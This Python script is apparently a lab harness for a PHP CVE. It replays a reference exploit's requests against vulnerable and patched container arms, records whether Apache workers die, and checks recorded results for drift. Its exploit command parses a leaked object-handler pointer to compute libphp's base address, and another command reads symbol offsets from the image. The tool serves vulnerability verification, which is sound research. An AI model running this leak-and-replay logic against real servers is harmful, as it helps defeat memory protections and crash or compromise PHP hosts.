#!/usr/bin/env python3
"""CVE-2026-150630 - measure the arms: what does this engine answer, and what does the fix change.

The lane's tables (arms, requests, the variant, the fixtures) live in gen_store_entry.py and are
imported here, so what this script measures, what the store claims and what gw-ab.py replays are one
set - see that file's docstring for why the project insists on that.

    ./poc.py --print-request            the request table, as the store's fixtures derive it
    ./poc.py url --arm vuln             the arm's base url (gw-ab.py and the gateway point at this)
    ./poc.py capture --all              send every request to every arm, write probes/<role>.json
    ./poc.py capture --arm vuln         ...or one arm
    ./poc.py check --all                re-send and diff against what is recorded; exit 1 on drift
    ./poc.py exploit --arm vuln         the reference exploit's own three requests, printed in order
    ./poc.py offsets                    the libphp addresses the exploit's arithmetic needs, from the image

Three things about this CVE shape the script, and none of them are visible in the sibling lanes:

* **A vulnerable arm answers by dying.** The response line is `HTTP/1.1 200`, the body is empty, and
  the connection ends before the chunked body is finished: `curl: (18) transfer closed with
  outstanding read data remaining`, which is what the reference records on its own build as
  `[!] connection ended: IncompleteRead(0 bytes read)`. Python's urllib reports that as a plain `200`
  with an empty body - the same answer the *fixed* arm gives - so the measurement would hide the
  finding inside the client. Every request is therefore sent with curl on the victim host, one
  invocation per request, in a single ssh round trip per arm: the record keeps the status, the byte
  count, curl's exit code and curl's error line, and `classify()` turns them into
  `answered | silent | died`. That third value is the one the entry is built on.

* **The pids are the proof.** `capture` also records the container's Apache worker pids before and
  after the round, the way CVE-2026-129496 does ("connection reset, new pid"), plus the container's
  log and the PHP error log the request produced. A claim that the worker died is a pid pair and two
  log files, not an adjective.

* **`check` exists because the fix is a version bump.** A recorded probe table rots the moment an arm
  is rebuilt from a different tag; `check` re-sends and diffs, and prints the fix in the direction of
  whichever file is now stale (lab/php-150185's `check --arm` rule).
"""
from __future__ import annotations

import argparse
import base64
import datetime
import json
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

import gen_store_entry as store                              # noqa: E402  (the lane's tables)

PROBES = HERE / "probes"
HOST = store.HOST                                            # ff-apache02, from lab/manifest.json


def now() -> str:
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def ssh_run(command: str, stdin: str = "", timeout: int = 180) -> str:
    """Run one command on the victim host. `stdin` goes to `bash -s`'s script, not to the command.

    (lab/php-150185 records the bug class: an `ssh host cmd` inside a `while read` loop eats the loop's
    stdin, so a five-arm loop ran once. Here the loop is in python and the script is passed explicitly.)
    """
    try:
        proc = subprocess.run(
            ["ssh", "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no",
             "-o", "ConnectTimeout=10", HOST, command],
            input=stdin, capture_output=True, text=True, timeout=timeout)
    except (subprocess.TimeoutExpired, OSError) as error:
        raise SystemExit("ssh %s failed: %s" % (HOST, error))
    if proc.returncode != 0 and not proc.stdout:
        raise SystemExit("ssh %s exited %d: %s" % (HOST, proc.returncode, proc.stderr.strip()[:400]))
    return proc.stdout


# ---------------------------------------------------------------------------------------------
# sending the requests
# ---------------------------------------------------------------------------------------------
def body_for(request: dict) -> bytes | None:
    """The request body: the reference's encoding for the ops requests, none for the plain GETs."""
    if request.get("ops"):
        return store.post_body(store.OPSETS[request["ops"]])
    if isinstance(request.get("body"), str):
        return request["body"].encode()
    return None


_REMOTE_LINE = """curl -sS -m 8 -X {method}{data_arg} -o "$d/{ident}.out" \\
  -w '%{{http_code}} %{{size_download}}' "{url}" >"$d/{ident}.res" 2>"$d/{ident}.err"; x=$?; \\
  printf '%s\\t%s\\t%s\\t%s\\t%s\\n' "{ident}" "$(cat "$d/{ident}.res")" "$x" \\
    "$(tr '\\n' ' ' <"$d/{ident}.err")" "$(head -c 96 "$d/{ident}.out" | base64 -w0)\""""



def _remote_request_line(url: str, request: dict) -> str:
    """One `curl` invocation, printed as `id<TAB>status bytes<TAB>exit<TAB>stderr<TAB>body_b64`.

    The body goes to a file first (`--data-binary @file`) so a POST body with `%` and `=` in it is
    sent byte-for-byte as ref/exploit.py builds it instead of being mangled by shell quoting, and the
    response body comes back base64'd and truncated - the payloads that matter here are `noops\\n`,
    `24\\n5656...` and nothing at all, and the truncation limit is the store's own
    `evidence_max_bytes` idea applied to a probe file.
    """
    method, ident = request["method"], request["id"]
    body = body_for(request)
    data_arg = " --data-binary @\"$d/%s.body\"" % ident if body is not None else ""
    return _REMOTE_LINE.format(method=method, data_arg=data_arg, ident=ident, url=url)

def probe_requests(base: str, requests: list[dict]) -> list[dict]:
    """Send `requests` to one arm and return one record per request."""
    script = ["set -u", "d=$(mktemp -d)", "trap 'rm -rf \"$d\"' EXIT"]
    for request in requests:
        body = body_for(request)
        if body is not None:
            script.append("printf '%%s' '%s' >\"$d/%s.body\""
                          % (body.decode("latin-1").replace("'", "'\\''"), request["id"]))
        script.append(_remote_request_line(base + request["path"], request))
    out = ssh_run("bash -s", stdin="\n".join(script) + "\n")
    records = []
    for line in out.splitlines():
        fields = line.split("\t")
        if len(fields) != 5:
            continue
        ident, code, exit_code, err, body_b64 = fields
        parts = code.split()          # `-w '%{http_code} %{size_download}'`, e.g. "200 6"
        try:
            body_text = base64.b64decode(body_b64).decode("latin-1")
        except Exception:                                     # noqa: BLE001 - keep the raw text
            body_text = body_b64
        records.append({"id": ident,
                        "status": int(parts[0]) if parts and parts[0].isdigit() else None,
                        "bytes": int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else None,
                        "curl_exit": int(exit_code) if exit_code.isdigit() else None,
                        "curl_error": err.strip(),
                        "body": body_text})
    return records


def classify(record: dict) -> str:
    """What kind of answer this is - the field the entry's whole claim rests on.

      died        headers arrived, the body never finished (`curl: (18)` / connection closed with a
                  non-zero exit and a `200` on the wire): the worker was killed mid-response, which is
                  the reference exploit's own symptom on its own build;
      silent      a complete response with zero bytes: the request ended inside the engine without
                  producing output - what the fix does, and also what a vulnerable arm whose memory
                  was not corrupted looks like before the request finishes;
      answered    a complete response with a body.
    """
    if record.get("status") is None:
        return "no-response"
    if record.get("curl_exit"):
        return "died"
    if record.get("bytes") == 0 or not record.get("body"):
        return "silent"
    return "answered"


def summarize(request: dict, record: dict) -> str:
    return "%s %s -> %s %sB %s" % (
        request["method"], request["path"], record["status"], record["bytes"],
        (json.dumps(record["body"][:64]) if record["body"] else (record["curl_error"] or "<empty>")))


def arm_role(args) -> list[str]:
    if args.arm == "all":
        return [row["role"] for row in store.read_arms()]
    return [store.arm(args.arm)["role"]]


# ---------------------------------------------------------------------------------------------
# one arm: the requests, its own state, its logs
# ---------------------------------------------------------------------------------------------
def worker_pids(container: str) -> list[str]:
    """Every process in the container, `pid cmd` - read out of /proc so no `ps` is needed.

    The reference app answers the `p` op with `getmypid()` for exactly this reason; on a vulnerable arm
    the body never arrives, so the pid is read from the container. A killed worker leaves a `<defunct>`
    entry and a fresh pid appears - the pair CVE-2026-129496 records as "connection reset, new pid".
    """
    out = ssh_run("sudo -n podman exec %s sh -c 'for p in /proc/[0-9]*; do "
                  "[ -r $p/cmdline ] && printf \"%%s %%s\\\\n\" \"${p#/proc/}\" "
                  "\"$(tr \"\\0\" \" \" < $p/cmdline | cut -c1-32)\"; done' 2>/dev/null" % container)
    return [line.strip() for line in out.splitlines() if line.strip()]


def x_powered_by(base: str) -> str:
    """The version the container claims, from its own headers.

    The fixed arm's body is empty by design, so the headers are the only half that exists on both arms;
    lab/apps/php.md refuses a version claim the container itself does not make, and the earlier
    attempt at this lane recorded `X-Powered-By: PHP/8.4.26` on the 8.4.29 arm's port before the
    containers were rebuilt - which is why the header is read here instead of taken from the tag.
    """
    out = ssh_run("curl -sS -I -m 8 %s/ 2>/dev/null | tr -d '\\r'" % base)
    for line in out.splitlines():
        if line.lower().startswith("x-powered-by"):
            return line.strip()
    return ""


def capture_arm(role: str) -> dict:
    row = store.arm(role)
    base = row["url"]
    pids_before = worker_pids(row["container"])
    raw = probe_requests(base, store.REQUESTS)
    by_id = {r["id"]: r for r in raw}
    records = []
    for request in store.REQUESTS:
        record = by_id.get(request["id"])
        if record is None:
            continue
        records.append({"id": request["id"], "method": request["method"], "path": request["path"],
                        "kind": request["kind"], "ops": request.get("ops"),
                        "outcome": classify(record), "summary": summarize(request, record),
                        **{k: record[k] for k in ("status", "bytes", "curl_exit", "curl_error")}})
    probe = {
        "arm": role,
        "captured_at": now(),
        "container": row["container"],
        "image": row["local_tag"],
        "ini": row["lab_ini"],
        "port": row["port"],
        "sapi": "apache2handler",
        "upstream": row["upstream"],
        "url": base,
        "version": row["version"],
        "x_powered_by": x_powered_by(base),
        "worker_pids_before": pids_before,
        "worker_pids_after": worker_pids(row["container"]),
        "requests": records,
    }
    PROBES.mkdir(exist_ok=True)
    (PROBES / ("%s.json" % role)).write_text(json.dumps(probe, indent=2) + "\n")
    (PROBES / ("%s.apache.log" % role)).write_text(
        ssh_run("sudo -n podman logs --tail 60 %s 2>&1" % row["container"]) + "\n")
    (PROBES / ("%s.php-error.log" % role)).write_text(
        ssh_run("sudo -n podman exec %s sh -c 'tail -n 40 /var/log/php-error.log 2>&1'"
                % row["container"]) + "\n")
    return probe


def check_arm(role: str) -> int:
    """Re-measure one arm and diff it against probes/<role>.json."""
    recorded = json.loads((PROBES / ("%s.json" % role)).read_text())
    again = capture_arm(role)
    old = {r["id"]: r["summary"] for r in recorded["requests"]}
    new = {r["id"]: r["summary"] for r in again["requests"]}
    drift = ["  %s\n    recorded: %s\n    now:      %s" % (rid, old[rid], new.get(rid))
             for rid in old if old[rid] != new.get(rid)]
    if drift:
        print("DRIFTED  %s (%d of %d requests differ from probes/%s.json)"
              % (role, len(drift), len(old), role))
        print("\n".join(drift))
        print("         fix: if the arm is right now, re-record with `poc.py capture --arm %s`; if it "
              "is not, the arm changed and the entry's evidence is stale." % role)
        return 1
    print("in sync  %s (%d requests match probes/%s.json)" % (role, len(old), role))
    return 0


# ---------------------------------------------------------------------------------------------
# the exploit transcript
# ---------------------------------------------------------------------------------------------
def exploit_arm(role: str) -> str:
    """The reference exploit's three requests, in its order, with its own parse applied.

    ref/exploit.py sends `[["s"],["r",0,56]]` and reads two lines - `strlen($text)` in decimal, then
    `bin2hex(substr($text,0,56))` - takes the first eight bytes of the hex as a little-endian pointer
    and subtracts `std_object_handlers` (0x5deb08, ref/exploit.py:9) to get libphp's base. The parse
    is printed when the arm answers and named when it does not, because an arm that dies has no bytes
    to parse; that difference is the finding, not a missing result.
    """
    row = store.arm(role)
    raw = {r["id"]: r for r in probe_requests(row["url"], [
        {"id": "leak", "method": "POST", "path": "/index.php", "ops": "leak"},
        {"id": "pid", "method": "POST", "path": "/index.php", "ops": "pid"},
        {"id": "cast", "method": "POST", "path": "/index.php", "ops": "cast"}])}
    lines = ["# CVE-2026-150630 - the reference exploit's requests replayed against %s (%s, %s)"
             % (role, row["local_tag"], row["url"]),
             "# ref: lab/php-150630/ref/exploit.py - three POSTs to one url; the body is the ops JSON",
             "# space-padded to 1024 bytes, base64'd and urlencoded (ref/exploit.py:14-19 send())."]
    for name in ("leak", "pid", "cast"):
        ops = store.OPSETS[name]
        record = raw.get(name, {})
        lines.append("")
        lines.append("## request %r  ops=%s" % (name, json.dumps(ops, separators=(",", ":"))))
        lines.append("## body   %s..." % (store.post_body(ops).decode()[:48]))
        if record.get("status") is None:
            lines.append("## answer %s" % (record.get("curl_error") or "no response"))
            lines.append("##        -> the request ran and the connection ended with the body "
                         "unfinished; nothing to parse")
            continue
        lines.append("## answer %s %s (%s bytes)"
                     % (record.get("status"), json.dumps((record.get("body") or "")[:80]),
                        record.get("bytes")))
        body = (record.get("body") or "").strip()
        if name == "leak" and body:
            parts = body.split("\n")
            try:
                strlen = int(parts[0])
                head = bytes.fromhex(parts[1][:56]) if len(parts) > 1 else b""
                lines.append("## parse  ref/exploit.py:30 -> strlen($text)=%d (0x%x)" % (strlen, strlen))
                if len(head) >= 8:
                    handlers = int.from_bytes(head[:8], "little")
                    lines.append("##        handlers=%#x -> libphp=%#x (handlers - 0x5deb08)"
                                 % (handlers, handlers - 0x5deb08))
                if head and set(head) == {0x56}:
                    lines.append("##        the 56 bytes are all 0x56 ('V'): the string is intact, so "
                                 "this answer reports the app's own value rather than the freed "
                                 "object's bytes - see the opcache note in conf/99-vuln.ini")
            except ValueError as error:
                lines.append("## parse  could not parse: %s" % error)
        if name == "pid" and body:
            lines.append("## parse  the Apache worker pid that answered: %s" % body)
    return "\n".join(lines) + "\n"


def offsets() -> str:
    """The addresses ref/exploit.py's arithmetic needs, read out of the image instead of trusted.

    The exploit needs two addresses from the exact libphp it targets: `std_object_handlers` (which it
    subtracts from a leaked handlers pointer to find libphp's base) and the `Box` class-entry offset
    (0x5c0c8, which turns a leaked `ce` into the object's address). Both belong to the reference's
    source-built 8.4.28. `nm -D` on the image this lane builds reports the same 0x5deb08 for 8.4.26,
    which is why the lane can quote the reference's arithmetic and still say it was checked here.
    """
    container = store.arm("vuln")["container"]
    out = ssh_run("sudo -n podman exec %s sh -c '"
                  "l=$(find /usr/local/lib -name \"libphp*.so*\" 2>/dev/null | head -1); "
                  "echo \"libphp_path=$l\"; "
                  "if command -v nm >/dev/null; then nm -D --defined-only \"$l\" 2>/dev/null | "
                  "grep -m1 std_object_handlers || echo \"nm: no std_object_handlers in $l\"; "
                  "else echo \"nm: binutils is not installed in php:*-apache images\"; fi; "
                  "echo \"maps_pid1=$(grep -m1 -o \"[0-9a-f]*-[0-9a-f]* .*libphp[^ ]*\" "
                  "/proc/1/maps 2>/dev/null)\"'" % container)
    return out


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0],
                                     formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--print-request", action="store_true",
                        help="print the request table (what the store's fixtures are made from)")
    parser.add_argument("command", nargs="?",
                        choices=["capture", "check", "exploit", "url", "offsets"])
    parser.add_argument("--arm", default="all")
    parser.add_argument("--all", dest="all_arms", action="store_true",
                        help="every arm in arms.tsv (the default when --arm is omitted)")
    args = parser.parse_args(argv)
    if args.all_arms:
        args.arm = "all"

    if args.print_request:
        for request in store.REQUESTS:
            print("%-9s %s" % (request["kind"], store.request_target(request)))
        return 0
    if not args.command:
        parser.print_help()
        return 2
    if args.command == "offsets":
        print(offsets())
        return 0
    if args.command == "url":
        print(store.arm(args.arm)["url"])
        return 0
    if args.command == "exploit":
        sys.stdout.write(exploit_arm("vuln" if args.arm == "all" else args.arm))
        return 0
    if args.command == "capture":
        return capture_all(args)
    if args.command == "check":
        return max(check_arm(role) for role in arm_role(args))
    return 2


def capture_all(args) -> int:
    rc = 0
    captured = {}
    for role in arm_role(args):
        try:
            captured[role] = capture_arm(role)
        except SystemExit as error:                    # ssh failed for one arm: keep the others
            print("FAILED   %s: %s" % (role, error))
            rc = 1
            continue
        print("captured %s: %d requests -> lab/php-150630/probes/%s.json"
              % (role, len(captured[role]["requests"]), role))
    if rc:
        return rc
    data = store.measured()
    arms = {role: json.loads((PROBES / ("%s.json" % role)).read_text())
            for role in [x["role"] for x in store.read_arms()] if (PROBES / ("%s.json" % role)).exists()}
    verdict, note = verdict_from(arms)
    data.update({"captured_at": now(), "arms": arms, "vuln_observed": verdict,
                 "verdict_note": note})
    store.MEASURED.write_text(json.dumps(data, indent=2, sort_keys=True) + "\n")
    print("recorded lab/php-150630/measured.json\n         %s" % note)
    return 0


def verdict_from(arms: dict) -> tuple[bool, str]:
    """Read the recorded arms and decide, in one sentence, whether the CVE is demonstrated.

    The pair the entry is built on is 8.4.26 (in range) against 8.4.29 (the fix), both built with
    conf/99-vuln.ini, so this compares those two and reports what the third arm (the fleet's own
    configuration) adds. It is deliberately not a boolean about "the vuln arm returned an error": the
    vuln arm and the patched arm can both return `200` with `0` bytes and only the `died`/`silent`
    distinction and the pids separate a killed worker from a terminated request.
    """
    def outcomes(role: str, kind: str | None = None) -> dict:
        out = {}
        for row in (arms.get(role, {}) or {}).get("requests", []):
            if kind is None or row.get("kind") == kind:
                out[row["id"]] = row.get("outcome")
        return out

    vuln_pos = outcomes("vuln", "positive")
    patched_all = outcomes("patched")
    if not vuln_pos or not patched_all:
        return False, "no measurement for vuln or patched yet"
    died = [i for i, o in vuln_pos.items() if o == "died"]
    patched_died = [i for i, o in patched_all.items() if o == "died"]
    fleet = outcomes("fleet")
    answered = [i for i, o in fleet.items() if o == "answered"]
    note = ("vuln 8.4.26: %d/%d declared positives ended the connection mid-response (%s); "
            "patched 8.4.29: %d/%d requests died, the rest answered or were silently empty; "
            "fleet 8.4.26 with opcache on: %d/%d answered with a body (%s)"
            % (len(died), len(vuln_pos), ", ".join(sorted(died)) or "none",
               len(patched_died), len(patched_all), len(answered), len(fleet),
               ", ".join(sorted(answered)[:3]) or "none"))
    return (bool(died) and not patched_died), note


if __name__ == "__main__":
    raise SystemExit(main())
